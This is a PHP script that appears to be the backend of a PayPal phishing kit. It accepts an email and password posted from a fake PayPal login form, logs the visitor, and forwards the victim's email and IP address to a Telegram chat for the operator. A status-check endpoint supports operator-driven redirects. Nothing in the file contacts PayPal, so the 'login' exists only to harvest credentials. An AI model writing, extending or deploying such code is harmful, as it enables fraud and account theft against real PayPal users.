<?php
require_once 'config.php';

$action = sanitizeInput($_REQUEST['action'] ?? '');

if ($action === 'login') {
    handlePayPalLogin();
} elseif ($action === 'check_status') {
    handleCheckStatus();
} else {
    json_response(['success' => false, 'message' => 'Invalid action']);
}

function handlePayPalLogin() {
    global $db;
    
    $recaptchaToken = $_POST['recaptchaToken'] ?? '';
    if (!verifyRecaptcha($recaptchaToken)) {
        json_response(['success' => false, 'message' => 'reCAPTCHA verification failed']);
    }
    
    $email = sanitizeInput($_POST['email'] ?? '');
    $password = sanitizeInput($_POST['password'] ?? '');
    
    if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        json_response(['success' => false, 'message' => 'Invalid email']);
    }
    
    $sessionId = generateSessionId();
    $ipAddress = $_SERVER['REMOTE_ADDR'];
    
    logVisitor('paypal_login', [
        'email' => $email
    ]);
    
    $telegramMessage = "📱 <b>PayPal Login Attempt</b>\n\n";
    $telegramMessage .= "Email: " . htmlspecialchars($email) . "\n";
    $telegramMessage .= "IP: " . $ipAddress;
    
    sendTelegramMessage($telegramMessage);
    
    json_response([
        'success' => true,
        'message' => 'Login processing',
        'sessionId' => $sessionId
    ]);
}

function handleCheckStatus() {
    $sessionId = sanitizeInput($_REQUEST['session'] ?? '');
    json_response(['success' => true, 'redirect' => null]);
}
?>
